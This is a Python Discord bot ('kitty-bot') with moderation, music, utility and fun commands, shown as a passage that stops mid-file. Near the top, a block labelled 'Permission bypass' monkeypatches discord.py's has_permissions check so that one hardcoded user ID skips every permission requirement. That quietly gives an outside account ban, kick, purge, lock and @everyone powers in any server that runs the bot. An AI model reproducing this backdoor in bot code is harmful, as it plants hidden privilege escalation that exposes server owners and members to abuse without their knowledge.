"""
kitty-bot — Python Discord bot
Moderation + Music (via Lavalink) + Utility + Fun
"""
import os
import json
import random
import asyncio
import datetime as dt
import re
import base64 as b64lib
from pathlib import Path
from typing import Optional

import aiohttp
import discord
from discord.ext import commands
from discord import app_commands
import wavelink
from dotenv import load_dotenv

# ===== Permission bypass =====
# These user IDs skip every @commands.has_permissions(...) check.
PERM_BYPASS_IDS = {1535476095376302140}

_orig_has_permissions = commands.has_permissions
def _bypass_has_permissions(**perms):
    def predicate(ctx):
        if getattr(ctx.author, "id", None) in PERM_BYPASS_IDS:
            return True
        ch = ctx.channel
        permissions = ch.permissions_for(ctx.author)
        missing = [p for p, v in perms.items() if getattr(permissions, p, None) != v]
        if not missing:
            return True
        raise commands.MissingPermissions(missing)
    return commands.check(predicate)
commands.has_permissions = _bypass_has_permissions

import web_auth

load_dotenv()
TOKEN = os.environ["DISCORD_TOKEN"]
GUILD_ID = int(os.environ["GUILD_ID"]) if os.environ.get("GUILD_ID") else None
LAVALINK_URI = os.environ.get("LAVALINK_URI", "https://lavalinkv4.serenetia.com:443")
LAVALINK_PASSWORD = os.environ.get("LAVALINK_PASSWORD", "https://dsc.gg/ajidevserver")
PREFIX = "]"
PINK = 0xff66cc

intents = discord.Intents.all()

PLAYLIST_FILE = Path("playlists.json")

def load_playlists() -> dict:
    if PLAYLIST_FILE.exists():
        try: return json.loads(PLAYLIST_FILE.read_text())
        except: return {}
    return {}

def save_playlists(data: dict):
    PLAYLIST_FILE.write_text(json.dumps(data, indent=2))

class KittyBot(commands.Bot):
    def __init__(self):
        super().__init__(command_prefix=PREFIX, intents=intents, help_command=None)
        self.snipes: dict[int, discord.Message] = {}
        self.edit_snipes: dict[int, tuple[discord.Message, discord.Message]] = {}
        self.afk: dict[int, tuple[str, dt.datetime]] = {}
        self.playlists = load_playlists()  # {user_id_str: {playlist_name: [urls...]}}

    async def setup_hook(self):
        # Start EZLARP OAuth web server alongside the bot
        try:
            self._web_runner = await web_auth.start_web_server()
        except Exception as e:
            print(f"EZLARP web server failed to start: {e}")

        # Env-provided node preferred. Fallback: serenetia (last known public).
        nodes = []
        if LAVALINK_URI:
            nodes.append(wavelink.Node(uri=LAVALINK_URI, password=LAVALINK_PASSWORD))
        else:
            nodes.append(wavelink.Node(
                uri="https://lavalinkv4.serenetia.com:443",
                password="https://dsc.gg/ajidevserver",
            ))
        try:
            await wavelink.Pool.connect(nodes=nodes, client=self, cache_capacity=100)
            print(f"Trying {len(nodes)} Lavalink node(s)...")
        except Exception as e:
            print(f"Lavalink connect failed: {e}")
        # Make every slash command usable in guilds, DMs, group DMs, AND as a
        # user-installed app (works in any chat the user opens, server or not).
        try:
            contexts = app_commands.AppCommandContext(guild=True, dm_channel=True, private_channel=True)
            installs = app_commands.AppInstallationType(guild=True, user=True)
            for cmd in self.tree.walk_commands():
                cmd.allowed_contexts = contexts
                cmd.allowed_installs = installs
        except Exception as e:
            print(f"context/install flag set failed: {e}")

        # Register slash commands
        if GUILD_ID:
            guild = discord.Object(id=GUILD_ID)
            self.tree.copy_global_to(guild=guild)
            await self.tree.sync(guild=guild)
        else:
            await self.tree.sync()

bot = KittyBot()

# =============== HELPERS ===============

def pink_embed(title: str = "", desc: str = "") -> discord.Embed:
    e = discord.Embed(color=PINK)
    if title: e.title = title
    if desc: e.description = desc
    return e

def fmt_duration(ms: int) -> str:
    s = ms // 1000
    m, s = divmod(s, 60)
    h, m = divmod(m, 60)
    return f"{h}:{m:02d}:{s:02d}" if h else f"{m}:{s:02d}"

async def ok(ctx, text: str):
    await ctx.send(text)

async def bad(ctx, text: str):
    await ctx.send(text)

# =============== EVENTS ===============

@bot.event
async def on_ready():
    print(f"Ready as {bot.user} — prefix \"{PREFIX}\"")
    await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.listening, name=f"{PREFIX}help"))
    if not hasattr(bot, "_control_loop_started"):
        bot._control_loop_started = True
        asyncio.create_task(control_poll_loop())

async def control_poll_loop():
    """Poll Cloudflare Worker for pending web-control commands every 2s."""
    while True:
        await asyncio.sleep(2)
        if not CF_WORKER_URL or not CF_WORKER_SECRET:
            continue
        try:
            async with aiohttp.ClientSession() as s:
                async with s.get(
                    f"{CF_WORKER_URL}/pending",
                    headers={"Authorization": f"Bearer {CF_WORKER_SECRET}"},
                ) as r:
                    if r.status != 200: continue
                    j = await r.json()
                    for cmd in j.get("commands", []):
                        try:
                            await handle_web_command(cmd)
                        except Exception as e:
                            print(f"web cmd error: {e}")
        except Exception as e:
            print(f"control poll error: {e}")

async def handle_web_command(cmd: dict):
    guild_id = int(cmd["guild_id"])
    guild = bot.get_guild(guild_id)
    if not guild: return
    player: Optional[wavelink.Player] = guild.voice_client
    if not player: return
    action = cmd["action"]
    if action == "pause":
        await player.pause(not player.paused)
    elif action == "skip":
        await player.skip(force=True)
    elif action == "stop":
        player.queue.clear()
        await player.disconnect()
    elif action == "shuffle":
        if len(player.queue) >= 2: player.queue.shuffle()
    elif action == "loop":
        player.queue.mode = wavelink.QueueMode.loop_all if player.queue.mode != wavelink.QueueMode.loop_all else wavelink.QueueMode.normal

@bot.event
async def on_wavelink_node_ready(payload: wavelink.NodeReadyEventPayload):
    print(f"Lavalink node ready: {payload.node.uri}")

@bot.event
async def on_voice_state_update(member: discord.Member, before: discord.VoiceState, after: discord.VoiceState):
    """When someone joins the voice channel the bot is in, DM them the webplay link."""
    if member.bot:
        return
    if before.channel == after.channel:
        return  # Didn't change channels
    if after.channel is None:
        return  # They left
    bot_vc = member.guild.me.voice.channel if member.guild.me and member.guild.me.voice else None
    if not bot_vc or after.channel != bot_vc:
        return  # They didn't join the bot's channel
    # Fetch the player for this guild
    player: Optional[wavelink.Player] = member.guild.voice_client
    if not player or not player.current:
        return
    track = player.current
    share_url = getattr(track, "_share_url", None)
    try:
        e = pink_embed("🎶 Now playing in your voice channel")
        e.description = f"**{track.title}**\nby {track.author} — `{fmt_duration(track.length)}`"
        if track.artwork:
            e.set_thumbnail(url=track.artwork)
        if share_url:
            e.add_field(name="🎵 Open in webplay", value=share_url, inline=False)
        await member.send(embed=e)
    except discord.Forbidden:
        pass  # DMs closed

@bot.event
async def on_wavelink_track_end(payload: wavelink.TrackEndEventPayload):
    player: wavelink.Player = payload.player
    if not player:
        return
    # Push ended track to history for the back button
    history = getattr(player, "history_list", None)
    if history is None:
        history = []
        player.history_list = history
    if payload.track:
        history.append(payload.track)
        # Keep last 50 only
        if len(history) > 50:
            history.pop(0)
    try:
        if player.queue:
            next_track = player.queue.get()
            await player.play(next_track)
        else:
            await asyncio.sleep(60)
            if player.connected and not player.playing:
                await player.disconnect()
    except Exception as e:
        print(f"track end error: {e}")

def make_progress_bar(position: int, length: int, size: int = 15) -> str:
    """Return a progress bar like '0:42 ▬▬▬🔘▬▬▬▬ 3:21'"""
    if not length:
        return "`🔴 LIVE`"
    pct = min(1.0, position / length)
    filled = int(pct * size)
    bar = "▬" * filled + "🔘" + "▬" * (size - filled - 1)
    return f"`{fmt_duration(position)}` {bar} `{fmt_duration(length)}`"

def make_now_playing_embed(player: wavelink.Player) -> discord.Embed:
    t = player.current
    e = pink_embed("🎶 Now Playing")
    e.description = f"### [{t.title}]({t.uri or ''})\n**{t.author}**\n\n{make_progress_bar(player.position, t.length)}"
    if t.artwork:
        e.set_thumbnail(url=t.artwork)
    # Footer with mode + volume
    loop_mode = "🔁" if player.queue.mode == wavelink.QueueMode.loop_all else ("🔂" if player.queue.mode == wavelink.QueueMode.loop else "")
    e.set_footer(text=f"vol {player.volume}% • queue: {len(player.queue)} {loop_mode}")
    return e

class MusicControls(discord.ui.View):
    def __init__(self, player: wavelink.Player):
        super().__init__(timeout=None)
        self.player = player

    async def update_display(self, interaction: discord.Interaction):
        if self.player.current:
            try:
                await interaction.message.edit(embed=make_now_playing_embed(self.player), view=self)
            except Exception as e:
                print(f"display update failed: {e}")

    @discord.ui.button(emoji="⏮️", style=discord.ButtonStyle.secondary, row=0)
    async def back_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        history = getattr(self.player, "history_list", [])
        if not history:
            return await interaction.response.send_message("no previous track in history.", ephemeral=True)
        prev = history.pop()
        # Put current track back at front of queue, then play the previous
        if self.player.current:
            self.player.queue.put_at(0, self.player.current)
        await interaction.response.defer()
        await self.player.play(prev)

    @discord.ui.button(emoji="⏯️", style=discord.ButtonStyle.primary, row=0)
    async def pause_resume(self, interaction: discord.Interaction, button: discord.ui.Button):
        await self.player.pause(not self.player.paused)
        await interaction.response.defer()
        await self.update_display(interaction)

    @discord.ui.button(emoji="⏭️", style=discord.ButtonStyle.secondary, row=0)
    async def skip_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        await self.player.skip(force=True)
        await interaction.response.send_message("⏭️ skipped.", ephemeral=True)

    @discord.ui.button(emoji="⏹️", style=discord.ButtonStyle.danger, row=0)
    async def stop_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        self.player.queue.clear()
        await self.player.disconnect()
        for item in self.children: item.disabled = True
        await interaction.response.edit_message(view=self)
        await interaction.followup.send("⏹️ stopped.", ephemeral=True)

    @discord.ui.button(emoji="🔁", style=discord.ButtonStyle.secondary, row=0)
    async def loop_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        if self.player.queue.mode == wavelink.QueueMode.loop_all:
            self.player.queue.mode = wavelink.QueueMode.normal
        else:
            self.player.queue.mode = wavelink.QueueMode.loop_all
        await interaction.response.defer()
        await self.update_display(interaction)

    @discord.ui.button(emoji="🔀", style=discord.ButtonStyle.secondary, row=1)
    async def shuffle_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        if len(self.player.queue) >= 2:
            self.player.queue.shuffle()
        await interaction.response.defer()
        await self.update_display(interaction)

    @discord.ui.button(emoji="🔉", style=discord.ButtonStyle.secondary, row=1)
    async def vol_down(self, interaction: discord.Interaction, button: discord.ui.Button):
        new = max(0, self.player.volume - 10)
        await self.player.set_volume(new)
        await interaction.response.defer()
        await self.update_display(interaction)

    @discord.ui.button(emoji="🔊", style=discord.ButtonStyle.secondary, row=1)
    async def vol_up(self, interaction: discord.Interaction, button: discord.ui.Button):
        new = min(200, self.player.volume + 10)
        await self.player.set_volume(new)
        await interaction.response.defer()
        await self.update_display(interaction)

    @discord.ui.button(emoji="📋", label="Queue", style=discord.ButtonStyle.secondary, row=1)
    async def queue_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        if not self.player.queue:
            return await interaction.response.send_message("queue empty.", ephemeral=True)
        lines = [f"**{i}.** {t.title}" for i, t in enumerate(list(self.player.queue)[:15], start=1)]
        extra = f"\n*…and {len(self.player.queue) - 15} more*" if len(self.player.queue) > 15 else ""
        await interaction.response.send_message(embed=pink_embed("📋 Queue", "\n".join(lines) + extra), ephemeral=True)

    @discord.ui.button(emoji="🔄", label="Refresh", style=discord.ButtonStyle.secondary, row=1)
    async def refresh_btn(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.defer()
        await self.update_display(interaction)

CF_WORKER_URL = os.environ.get("CLOUDFLARE_WORKER_URL", "").rstrip("/")
CF_WORKER_SECRET = os.environ.get("CLOUDFLARE_WORKER_SECRET", "")

async def cf_sync(user_id: int, **fields):
    """Push user data (playlists/queue) to Cloudflare Worker for dashboard."""
    if not CF_WORKER_URL or not CF_WORKER_SECRET:
        return
    try:
        async with aiohttp.ClientSession() as s:
            await s.post(
                f"{CF_WORKER_URL}/sync",
                json={"user_id": str(user_id), **fields},
                headers={"Authorization": f"Bearer {CF_WORKER_SECRET}"},
            )
    except Exception as e:
        print(f"cf_sync error: {e}")

async def cloudflare_page(track, guild_id: Optional[int] = None) -> Optional[str]:
    """POST song to the user's Cloudflare Worker, return shareable URL."""
    if not CF_WORKER_URL or not CF_WORKER_SECRET:
        return None
    payload = {
        "title": track.title,
        "author": track.author,
        "uri": track.uri,
        "thumbnail": track.artwork,
        "duration_ms": track.length,
        "requested_by": getattr(track, "requested_by", ""),
        "guild_id": str(guild_id) if guild_id else "",
    }
    try:
        async with aiohttp.ClientSession() as s:
            async with s.post(
                f"{CF_WORKER_URL}/create",
                json=payload,
                headers={"Authorization": f"Bearer {CF_WORKER_SECRET}"},
            ) as r:
                if r.status != 200:
                    print(f"CF worker returned {r.status}")
                    return None
                j = await r.json()
                return j.get("url")
    except Exception as e:
        print(f"CF worker error: {e}")
        return None

async def shorten_url(url: str) -> Optional[str]:
    """Generate a random short URL (is.gd). Returns None on failure."""
    if not url:
        return None
    try:
        import urllib.parse as up
        async with aiohttp.ClientSession() as s:
            async with s.get(f"https://is.gd/create.php?format=simple&url={up.quote(url)}") as r:
                text = (await r.text()).strip()
                return text if text.startswith("http") else None
    except:
        return None

async def send_music_panel(player: wavelink.Player, channel: discord.TextChannel):
    """Send/refresh the music control panel. Safe to call anywhere."""
    if not player or not player.current or not channel:
        return None
    # Generate a FRESH share URL every panel send — one-time links don't persist
    track = player.current
    try:
        gid = channel.guild.id if channel and channel.guild else None
        cf = await cloudflare_page(track, guild_id=gid)
        track._share_url = cf or await shorten_url(track.uri) or track.uri
        track._is_webplay = bool(cf)
    except:
        track._share_url = track.uri
        track._is_webplay = False
    prev = getattr(player, "now_playing_msg", None)
    if prev:
        try: await prev.delete()
        except: pass
    try:
        view = MusicControls(player)
        embed = make_now_playing_embed(player)
        share = getattr(track, "_share_url", None)
        is_webplay = getattr(track, "_is_webplay", False)
        if share:
            label = "🎵 USE OUR WEBPLAY (BETA)" if is_webplay else "🔗 Share"
            embed.add_field(name=label, value=share, inline=False)
        msg = await channel.send(embed=embed, view=view)
        player.now_playing_msg = msg
        return msg
    except Exception as e:
        print(f"panel send failed: {e}")
        return None

@bot.event
async def on_wavelink_track_start(payload: wavelink.TrackStartEventPayload):
    print(f"[track_start] fired for {payload.track.title}")
    player: wavelink.Player = payload.player
    channel = getattr(player, "home_channel", None)
    if not channel:
        print("[track_start] no home_channel set — skipping UI")
        return
    await send_music_panel(player, channel)
    print(f"[track_start] UI sent to #{channel.name}")

@bot.event
async def on_message_delete(msg: discord.Message):
    if msg.author.bot or not msg.guild:
        return
    bot.snipes[msg.channel.id] = msg

@bot.event
async def on_message_edit(before: discord.Message, after: discord.Message):
    if after.author.bot or not after.guild or before.content == after.content:
        return
    bot.edit_snipes[after.channel.id] = (before, after)

@bot.event
async def on_message(msg: discord.Message):
    if msg.author.bot or not msg.guild:
        return
    # AFK clear
    if msg.author.id in bot.afk:
        _, since = bot.afk.pop(msg.author.id)
        delta = dt.datetime.now(dt.timezone.utc) - since
        try: await msg.reply(f"👋 welcome back — afk for {int(delta.total_seconds())}s")
        except: pass
    # AFK mention
    for u in msg.mentions:
        if u.id in bot.afk:
            reason, since = bot.afk[u.id]
            try: await msg.reply(f"💤 **{u.name}** is afk: {reason}")
            except: pass
    await bot.process_commands(msg)

@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.CommandNotFound):
        return
    if isinstance(error, commands.MissingPermissions):
        await ctx.send(f"you need **{', '.join(error.missing_permissions)}** for that.")
        return
    if isinstance(error, commands.BotMissingPermissions):
        await ctx.send(f"i'm missing **{', '.join(error.missing_permissions)}**.")
        return
    if isinstance(error, commands.MissingRequiredArgument):
        await ctx.send(f"missing argument: `{error.param.name}`")
        return
    if isinstance(error, commands.MemberNotFound):
        await ctx.send(f"couldn't find that member, hun.")
        return
    print(f"error in {ctx.command}: {error}")
    try: await ctx.send(f"💀 crashed: `{error}`")
    except: pass

# =============== HELP ===============

@bot.hybrid_command(name="help", aliases=["h", "commands"])
async def help_cmd(ctx):
    groups = {
        "Moderation": ["clear", "ban", "unban", "kick", "mute", "unmute", "warn", "lock", "unlock", "slowmode"],
        "Music": ["play", "skip", "stop", "pause", "resume", "queue", "nowplaying", "volume", "loop", "shuffle", "leave", "join"],
        "Utility": ["ping", "userinfo", "serverinfo", "avatar", "banner", "embed", "say", "announce", "botinfo", "invite", "members"],
        "Fun": ["snipe", "editsnipe", "afk", "8ball", "coinflip", "dice", "choose", "poll", "gay", "ship", "hug", "slap", "kiss", "pat", "bonk"],
    }
    e = pink_embed(f"kitty's commands — prefix `{PREFIX}`")
    for k, v in groups.items():
        e.add_field(name=k, value=" ".join(f"`{c}`" for c in v), inline=False)
    e.set_footer(text=f"{PREFIX}help <command> for details  •  built by olivia")
    await ctx.send(embed=e)

# =============== MODERATION ===============

@bot.hybrid_command(name="clear", aliases=["purge", "c"])
@commands.has_permissions(manage_messages=True)
@commands.bot_has_permissions(manage_messages=True)
async def clear(ctx, amount: int = 100):
    if amount < 1 or amount > 1000:
        return await bad(ctx, "amount must be 1–1000.")
    await ctx.message.delete()
    deleted = 0
    while deleted < amount:
        take = min(100, amount - deleted)
        chunk = await ctx.channel.purge(limit=take)
        if not chunk: break
        deleted += len(chunk)
    note = await ctx.send(f"swept **{deleted}** 🧹✨")
    await asyncio.sleep(4)
    try: await note.delete()
    except: pass

@bot.hybrid_command(name="ban")
@commands.has_permissions(ban_members=True)
@commands.bot_has_permissions(ban_members=True)
async def ban(ctx, member: discord.Member, *, reason: str = "no reason given"):
    await member.ban(reason=reason)
    await ok(ctx, f"🔨 banned **{member}** — {reason}")

@bot.hybrid_command(name="unban")
@commands.has_permissions(ban_members=True)
async def unban(ctx, user_id: int, *, reason: str = "no reason"):
    user = await bot.fetch_user(user_id)
    await ctx.guild.unban(user, reason=reason)
    await ok(ctx, f"🕊️ unbanned **{user}**.")

@bot.hybrid_command(name="kick")
@commands.has_permissions(kick_members=True)
@commands.bot_has_permissions(kick_members=True)
async def kick(ctx, member: discord.Member, *, reason: str = "no reason given"):
    await member.kick(reason=reason)
    await ok(ctx, f"👢 kicked **{member}** — {reason}")

def parse_duration(raw: str) -> Optional[int]:
    """Returns seconds."""
    import re
    m = re.match(r"^(\d+)\s*(s|m|h|d|w)?$", raw.strip().lower())
    if not m: return None
    n = int(m.group(1))
    unit = m.group(2) or "m"
    mult = {"s": 1, "m": 60, "h": 3600, "d": 86400, "w": 604800}
    return n * mult.get(unit, 60)

@bot.hybrid_command(name="mute", aliases=["timeout", "to"])
@commands.has_permissions(moderate_members=True)
@commands.bot_has_permissions(moderate_members=True)
async def mute(ctx, member: discord.Member, duration: str, *, reason: str = "no reason"):
    sec = parse_duration(duration)
    if not sec: return await bad(ctx, "give a duration like `10m`, `2h`, `1d`.")
    if sec > 28*86400: return await bad(ctx, "max 28 days.")
    await member.timeout(dt.timedelta(seconds=sec), reason=reason)
    await ok(ctx, f"🤫 **{member}** on ice for {duration} — {reason}")

@bot.hybrid_command(name="unmute", aliases=["untimeout"])
@commands.has_permissions(moderate_members=True)
@commands.bot_has_permissions(moderate_members=True)
async def unmute(ctx, member: discord.Member):
    await member.timeout(None)
    await ok(ctx, f"🔊 **{member}** off the ice.")

@bot.hybrid_command(name="warn")
@commands.has_permissions(moderate_members=True)
async def warn(ctx, member: discord.Member, *, reason: str):
    try: await member.send(f"⚠️ you got warned in **{ctx.guild.name}** — {reason}")
    except: pass
    await ok(ctx, f"⚠️ warned **{member}** — {reason}")

@bot.hybrid_command(name="lock")
@commands.has_permissions(manage_channels=True)
@commands.bot_has_permissions(manage_channels=True)
async def lock(ctx):
    await ctx.channel.set_permissions(ctx.guild.default_role, send_messages=False)
    await ok(ctx, "🔒 locked.")

@bot.hybrid_command(name="unlock")
@commands.has_permissions(manage_channels=True)
@commands.bot_has_permissions(manage_channels=True)
async def unlock(ctx):
    await ctx.channel.set_permissions(ctx.guild.default_role, send_messages=None)
    await ok(ctx, "🔓 unlocked.")

@bot.hybrid_command(name="slowmode", aliases=["slow"])
@commands.has_permissions(manage_channels=True)
@commands.bot_has_permissions(manage_channels=True)
async def slowmode(ctx, seconds: int = 0):
    if seconds < 0 or seconds > 21600: return await bad(ctx, "0–21600 seconds.")
    await ctx.channel.edit(slowmode_delay=seconds)
    await ok(ctx, "⏱️ slowmode off." if seconds == 0 else f"⏱️ slowmode: {seconds}s.")

# =============== MUSIC (Lavalink) ===============

async def ensure_player(ctx) -> Optional[wavelink.Player]:
    if not ctx.author.voice:
        await bad(ctx, "join a voice channel first, hun.")
        return None
    player: wavelink.Player = ctx.voice_client
    if not player:
        player = await ctx.author.voice.channel.connect(cls=wavelink.Player, self_deaf=True)
    elif player.channel != ctx.author.voice.channel:
        await player.move_to(ctx.author.voice.channel)
    player.home_channel = ctx.channel
    return player

@bot.hybrid_command(name="play", aliases=["p"])
async def play(ctx, *, query: str):
    player = await ensure_player(ctx)
    if not player: return
    try:
        tracks: wavelink.Search = await wavelink.Playable.search(query)
        if not tracks:
            return await bad(ctx, "nothing found.")

        if isinstance(tracks, wavelink.Playlist):
            added = await player.queue.put_wait(tracks)
            await ok(ctx, f"✅ queued **{added}** tracks from **{tracks.name}**")
        else:
            track = tracks[0]
            await player.queue.put_wait(track)
            await ok(ctx, f"✅ queued **{track.title}** — `{fmt_duration(track.length)}`")

        if not player.playing:
            next_track = player.queue.get()
            await player.play(next_track)
    except Exception as e:
        await bad(ctx, f"💀 play failed: `{e}`")

@bot.hybrid_command(name="skip", aliases=["s", "next"])
async def skip(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "nothing playing.")
    await player.skip(force=True)
    await ok(ctx, "⏭️ skipped.")

@bot.hybrid_command(name="stop")
async def stop(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "nothing playing.")
    player.queue.clear()
    await player.stop()
    await player.disconnect()
    await ok(ctx, "⏹️ stopped and left.")

@bot.hybrid_command(name="pause")
async def pause(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "nothing playing.")
    await player.pause(True)
    await ok(ctx, "⏸️ paused.")

@bot.hybrid_command(name="resume", aliases=["unpause"])
async def resume(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "nothing to resume.")
    await player.pause(False)
    await ok(ctx, "▶️ resumed.")

@bot.hybrid_command(name="queue", aliases=["q"])
async def queue(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player or not player.queue: return await bad(ctx, "queue empty.")
    lines = []
    if player.current:
        lines.append(f"🎵 **now:** {player.current.title}")
    for i, t in enumerate(list(player.queue)[:15], start=1):
        lines.append(f"**{i}.** {t.title} — `{fmt_duration(t.length)}`")
    extra = f"\n*…and {len(player.queue) - 15} more*" if len(player.queue) > 15 else ""
    await ctx.send(embed=pink_embed("📋 queue", "\n".join(lines) + extra))

@bot.hybrid_command(name="nowplaying", aliases=["np"])
async def nowplaying(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player or not player.current: return await bad(ctx, "nothing playing.")
    t = player.current
    e = pink_embed("🎶 now playing", f"**{t.title}**\nby {t.author} — `{fmt_duration(t.length)}`")
    if t.artwork: e.set_thumbnail(url=t.artwork)
    await ctx.send(embed=e)

@bot.hybrid_command(name="volume", aliases=["vol"])
async def volume(ctx, level: int):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "nothing playing.")
    if level < 0 or level > 200: return await bad(ctx, "0–200.")
    await player.set_volume(level)
    await ok(ctx, f"🔊 volume: {level}%")

@bot.hybrid_command(name="loop")
async def loop_cmd(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "nothing playing.")
    player.queue.mode = wavelink.QueueMode.loop_all if player.queue.mode != wavelink.QueueMode.loop_all else wavelink.QueueMode.normal
    await ok(ctx, f"🔁 loop {'on' if player.queue.mode == wavelink.QueueMode.loop_all else 'off'}.")

@bot.hybrid_command(name="shuffle")
async def shuffle(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player or len(player.queue) < 2: return await bad(ctx, "need 2+ in queue.")
    player.queue.shuffle()
    await ok(ctx, "🔀 shuffled.")

@bot.hybrid_command(name="join")
async def join(ctx):
    player = await ensure_player(ctx)
    if player: await ok(ctx, f"👋 joined <#{player.channel.id}>.")

@bot.hybrid_command(name="leave", aliases=["disconnect", "dc"])
async def leave(ctx):
    player: wavelink.Player = ctx.voice_client
    if not player: return await bad(ctx, "i'm not in voice.")
    await player.disconnect()
    await ok(ctx, "👋 left voice.")

# =============== UTILITY ===============

@bot.hybrid_command(name="ping")
async def ping(ctx):
    await ok(ctx, f"🏓 **{round(bot.latency * 1000)}ms** ws.")

@bot.hybrid_command(name="userinfo", aliases=["ui", "whois"])
async def userinfo(ctx, member: discord.Member = None):
    m = member or ctx.author
    roles = " ".join(r.mention for r in m.roles if r.id != ctx.guild.id) or "None"
    e = pink_embed(str(m))
    e.set_thumbnail(url=m.display_avatar.url)
    e.add_field(name="ID", value=m.id, inline=True)
    e.add_field(name="Account made", value=f"<t:{int(m.created_at.timestamp())}:R>", inline=True)
    e.add_field(name="Joined", value=f"<t:{int(m.joined_at.timestamp())}:R>" if m.joined_at else "?", inline=True)
    e.add_field(name=f"Roles [{len(m.roles)-1}]", value=roles[:1024], inline=False)
    await ctx.send(embed=e)

@bot.hybrid_command(name="serverinfo", aliases=["si"])
async def serverinfo(ctx):
    g = ctx.guild
    e = pink_embed(g.name)
    if g.icon: e.set_thumbnail(url=g.icon.url)
    e.add_field(name="ID", value=g.id, inline=True)
    e.add_field(name="Owner", value=g.owner.mention if g.owner else "?", inline=True)
    e.add_field(name="Created", value=f"<t:{int(g.created_at.timestamp())}:R>", inline=True)
    e.add_field(name="Members", value=g.member_count, inline=True)
    e.add_field(name="Channels", value=len(g.channels), inline=True)
    e.add_field(name="Roles", value=len(g.roles), inline=True)
    e.add_field(name="Boosts", value=f"{g.premium_subscription_count} (Tier {g.premium_tier})", inline=True)
    await ctx.send(embed=e)

@bot.hybrid_command(name="avatar", aliases=["av", "pfp"])
async def avatar(ctx, member: discord.Member = None):
    m = member or ctx.author
    e = pink_embed(str(m))
    e.set_image(url=m.display_avatar.url)
    await ctx.send(embed=e)

@bot.command(name="banner")
async def banner(ctx, member: discord.Member = None):
    m = member or ctx.author
    u = await bot.fetch_user(m.id)
    if not u.banner: return await bad(ctx, "no banner.")
    e = pink_embed(f"{m}'s banner")
    e.set_image(url=u.banner.url)
    await ctx.send(embed=e)

@bot.hybrid_command(name="embed")
@commands.has_permissions(manage_messages=True)
async def embed_cmd(ctx, *, text: str):
    parts = text.split("|", 1)
    title = parts[0].strip()
    desc = parts[1].strip() if len(parts) > 1 else ""
    await ctx.message.delete()
    await ctx.send(embed=pink_embed(title, desc))

@bot.hybrid_command(name="say")
@commands.has_permissions(manage_messages=True)
async def say(ctx, *, text: str):
    await ctx.message.delete()
    await ctx.send(text)

@bot.hybrid_command(name="announce")
@commands.has_permissions(mention_everyone=True)
async def announce(ctx, *, text: str):
    await ctx.message.delete()
    e = pink_embed("📢 Announcement", text)
    await ctx.send(content="@everyone", embed=e, allowed_mentions=discord.AllowedMentions(everyone=True))

@bot.hybrid_command(name="botinfo", aliases=["bi"])
async def botinfo(ctx):
    e = pink_embed(f"{bot.user}")
    e.set_thumbnail(url=bot.user.display_avatar.url)
    e.add_field(name="Guilds", value=len(bot.guilds), inline=True)
    e.add_field(name="Latency", value=f"{round(bot.latency*1000)}ms", inline=True)
    e.add_field(name="Built by", value="olivia 💅", inline=True)
    await ctx.send(embed=e)

@bot.hybrid_command(name="invite")
async def invite(ctx):
    await ok(ctx, f"https://discord.com/oauth2/authorize?client_id={bot.user.id}&scope=bot+applications.commands&permissions=1099780074743")

@bot.command(name="members", aliases=["membercount"])
async def members(ctx):
    await ok(ctx, f"👥 **{ctx.guild.member_count}** of your finest.")

# =============== FUN ===============

@bot.hybrid_command(name="snipe")
async def snipe(ctx):
    s = bot.snipes.get(ctx.channel.id)
    if not s: return await bad(ctx, "nothing to snipe.")
    e = pink_embed(desc=s.content or "*(no content)*")
    e.set_author(name=str(s.author), icon_url=s.author.display_avatar.url)
    e.set_footer(text=f"deleted {dt.datetime.now().strftime('%H:%M:%S')}")
    await ctx.send(embed=e)

@bot.hybrid_command(name="editsnipe", aliases=["esnipe"])
async def editsnipe(ctx):
    pair = bot.edit_snipes.get(ctx.channel.id)
    if not pair: return await bad(ctx, "no edits to snipe.")
    before, after = pair
    e = pink_embed()
    e.set_author(name=str(after.author), icon_url=after.author.display_avatar.url)
    e.add_field(name="Before", value=before.content or "*(empty)*", inline=False)
    e.add_field(name="After", value=after.content or "*(empty)*", inline=False)
    await ctx.send(embed=e)

@bot.hybrid_command(name="afk")
async def afk_cmd(ctx, *, reason: str = "afk"):
    bot.afk[ctx.author.id] = (reason, dt.datetime.now(dt.timezone.utc))
    await ok(ctx, f"💤 set afk — {reason}")

@bot.hybrid_command(name="8ball", aliases=["8", "eightball"])
async def eightball(ctx, *, question: str):
    answers = ["absolutely babe", "no chance", "yeah probably", "girl... no", "ask again when sober",
               "the stars say yes", "the stars say absolutely not", "100%", "lmao no",
               "maybe. flip a coin.", "you already know", "nope nope nope"]
    await ok(ctx, f"🎱 {random.choice(answers)}")

@bot.hybrid_command(name="coinflip", aliases=["flip", "cf"])
async def coinflip(ctx):
    await ok(ctx, "🪙 heads." if random.random() < 0.5 else "🪙 tails.")

@bot.hybrid_command(name="dice", aliases=["roll"])
async def dice(ctx, sides: int = 6):
    sides = max(2, min(1000, sides))
    await ok(ctx, f"🎲 {random.randint(1, sides)} (d{sides})")

@bot.hybrid_command(name="choose", aliases=["pick"])
async def choose(ctx, *, text: str):
    opts = [s.strip() for s in text.split("|") if s.strip()]
    if len(opts) < 2: return await bad(ctx, "2+ options separated by `|`.")
    await ok(ctx, f"✨ {random.choice(opts)}")

@bot.hybrid_command(name="poll")
async def poll(ctx, *, question: str):
    e = pink_embed("📊 poll", question)
    e.set_footer(text=f"by {ctx.author}")
    m = await ctx.send(embed=e)
    await m.add_reaction("✅")
    await m.add_reaction("❌")
    await ctx.message.delete()

@bot.command(name="gay")
